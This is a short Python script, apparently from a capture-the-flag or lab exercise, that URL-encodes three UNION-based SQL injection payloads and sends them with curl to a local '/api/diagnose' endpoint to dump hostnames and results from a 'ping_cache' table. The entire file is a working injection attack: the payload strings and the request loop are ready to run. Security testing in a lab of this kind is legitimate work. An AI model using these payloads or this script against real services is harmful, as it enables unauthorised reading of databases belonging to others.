import subprocess
import urllib.parse

# The query returns 1 row from UNION (the data row) and potentially data from the original ping query
# Let me get the second row specifically
tests = [
    # Get row where hostname is NOT the injected stuff
    "localhost' UNION SELECT result FROM ping_cache ORDER BY rowid DESC LIMIT 1--",
    # Get just the different hostnames
    "localhost' UNION SELECT hostname FROM ping_cache ORDER BY rowid--",
    # Try with GROUP_CONCAT
    "localhost' UNION SELECT GROUP_CONCAT(hostname || ':' || result, '||') FROM ping_cache--",
]

for t in tests:
    encoded = urllib.parse.quote(t, safe='')
    url = f"http://127.0.0.1:26786/api/diagnose?target={encoded}"
    result = subprocess.run(['curl', '-s', url], capture_output=True, text=True, timeout=5)
    print(f"Test: {t}")
    print(f"Response:\n{result.stdout}")
    print("=" * 60)

